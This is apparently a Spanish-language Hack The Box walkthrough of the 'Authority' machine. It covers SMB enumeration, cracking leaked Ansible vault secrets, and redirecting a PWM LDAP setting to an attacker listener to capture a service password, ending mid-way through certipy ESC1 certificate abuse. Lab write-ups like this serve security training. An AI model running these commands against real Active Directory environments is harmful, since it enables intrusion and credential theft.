---
hidden: true
icon: microsoft
---

# Authority

{% embed url="https://app.hackthebox.com/machines/Authority" %}

{% hint style="warning" %}
**Skills**

*
{% endhint %}

## Reconnaissance&#x20;

esapce de travail&#x20;

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.229.56
```

<figure><img src="../../.gitbook/assets/image (3386).png" alt=""><figcaption></figcaption></figure>

scan nmap&#x20;

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.229.56  -oG allPorts
```

ports&#x20;

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,8443,9389,47001,49664,49665,49666,49667,49671,49680,49681,49684,49687,49690,49698,59138,59146

<figure><img src="../../.gitbook/assets/image (3387).png" alt=""><figcaption></figcaption></figure>

scan version&#x20;

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,8443,9389,47001,49664,49665,49666,49667,49671,49680,49681,49684,49687,49690,49698,59138,59146 10.129.229.56 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3374).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3375).png" alt=""><figcaption></figcaption></figure>

ponemos esto en el etc hosts

```bash
echo '10.129.229.56 authority.htb.corp htb.corp ' >> /etc/hosts
```

vamos con smbmap enumerar con el usuairop guest

```bash
smbmap -H "10.129.229.56" -u 'guest' -p ''
```

y vemos que hay la caprte development en read only

<figure><img src="../../.gitbook/assets/image (3376).png" alt=""><figcaption></figcaption></figure>

nos conectamos&#x20;

```bash
smbclient --user 'guest' "//10.129.229.56/Development"
```

y hay estas 4 careptas

ADCS\
LDAP\
PWM\
SHARE

nos lo llevmaos todo&#x20;

```bash
recurse ON
prompt OFF
mget *
```

<figure><img src="../../.gitbook/assets/image (3378).png" alt=""><figcaption></figcaption></figure>

de estos arcgivos podemos conseguir varia informaicon intersante

```bash
grep -rIn -- 'pass' .
```

ADCS

```bash
./main.yml:12:ca_passphrase: SuP3rS3creT
./main.yml:29:#     passphrase: S3creT
```

<figure><img src="../../.gitbook/assets/image (3379).png" alt=""><figcaption></figcaption></figure>

y en PWM vemos crededenciales de tomcat&#x20;

```bash
./ansible_inventory:2:ansible_password: Welcome1
./templates/tomcat-users.xml.j2:7:<user username="admin" password="T0mc@tAdm1n" roles="manager-gui"/>  
./templates/tomcat-users.xml.j2:8:<user username="robot" password="T0mc@tR00t" roles="manager-script"/>
```

<figure><img src="../../.gitbook/assets/image (3380).png" alt=""><figcaption></figcaption></figure>

en PWM encontramos en default un main.yml con este conetenido&#x20;

```bash
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp
pwm_http_port: "{{ http_port }}"
pwm_https_port: "{{ https_port }}"
pwm_https_enable: true

pwm_require_ssl: false

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          6134353663663462373265633832356663356239383039640a346431373431666433343434366139
          35653634376333666234613466396534343030656165396464323564373334616262613439343033
          6334326263326364380a653034313733326639323433626130343834663538326439636232306531
          3438

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          3335616263326464633832376261306131303337653964350a363663623132353136346631396662
          38656432323830393339336231373637303535613636646561653637386634613862316638353530
          3930356637306461350a316466663037303037653761323565343338653934646533663365363035
          6531

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          3437333035366235613437373733316635313530326639330a643034623530623439616136363563
          34646237336164356438383034623462323531316333623135383134656263663266653938333334
          3238343230333633350a646664396565633037333431626163306531336336326665316430613566
          3764
```

vamos a poner paracada hash en un fichero hash y con ansible2john.py lo convertimso

```bash
ansible2john.py hash1.txt > hash1

ansible2john.py hash22.txt > hash

ansible2john.py hash3.txt > hash3
```

<figure><img src="../../.gitbook/assets/image (3382).png" alt=""><figcaption></figcaption></figure>

y lo crackeamos con el rockyou

```bash
john --wordlist=`fzf-wordlists` hash1
john --wordlist=`fzf-wordlists` hash2
john --wordlist=`fzf-wordlists` hash3
```

este es el oasswird oara  todos

* !@#$%^&\*

<figure><img src="../../.gitbook/assets/image (3383).png" alt=""><figcaption></figcaption></figure>

entonces usaremos asnible vault para dectypt uno por uno&#x20;

```bash
cat hash1.txt | ansible-vault decrypt
```

* svc\_pwm

```bash
cat hash2.txt | ansible-vault decrypt
```

* pWm\_@dm!N\_!23

```bash
cat hash3.txt | ansible-vault decrypt
```

* DevT3st@123

nos conectamos en le puerto 8443 con esta contraseña DevT3st@123 en config manager&#x20;

<figure><img src="../../.gitbook/assets/image (3385).png" alt=""><figcaption></figcaption></figure>

y despeus al config editor con la pWm\_@dm!N\_!23

<figure><img src="../../.gitbook/assets/image (3388).png" alt=""><figcaption></figcaption></figure>

vamos a añadir un nuevo servidor ldap&#x20;

nso ponemos en escuaha puerto 389

```bash
nc -nvlp 389
```

añadimos nuestro servidor&#x20;

```bash
ldap://10.10.14.40:389
```

<figure><img src="../../.gitbook/assets/image (3389).png" alt=""><figcaption></figcaption></figure>

y nos llega esto las creds

{% code overflow="wrap" %}
```bash
0Y`T;CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb�lDaP_1n_th3_cle4r!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3391).png" alt=""><figcaption></figcaption></figure>

tenemos estas creds

* svc\_ldap
* lDaP\_1n\_th3\_cle4r!

verficamos y funcona

{% code overflow="wrap" %}
```bash
nxc smb 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
nxc smb 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' --shares
```
{% endcode %}

y tenemos acceso al la carpeta departemen tshares&#x20;

<figure><img src="../../.gitbook/assets/image (3392).png" alt=""><figcaption></figcaption></figure>

pero no hay nada dentro&#x20;

<figure><img src="../../.gitbook/assets/image (3393).png" alt=""><figcaption></figcaption></figure>

vamos con nxc los certifcador y vemos que hay uno&#x20;

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.229.56 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -M adcs
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3394).png" alt=""><figcaption></figcaption></figure>

vamos a ver si es vuln y nos dice que es uvln a ESC1 con este ca AUTHORITY-CA y estew template name CorpVPN

{% code overflow="wrap" %}
```bash
certipy find -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -vulnerable -stdout
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3395).png" alt=""><figcaption></figcaption></figure>

vamos ea exeuctare&#x20;

{% code overflow="wrap" %}
```bash
certipy req -u svc_ldap@authority.htb -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.229.56 -ca AUTHORITY-CA -template CorpVPN -upn administratorce
```
{% endcode %}
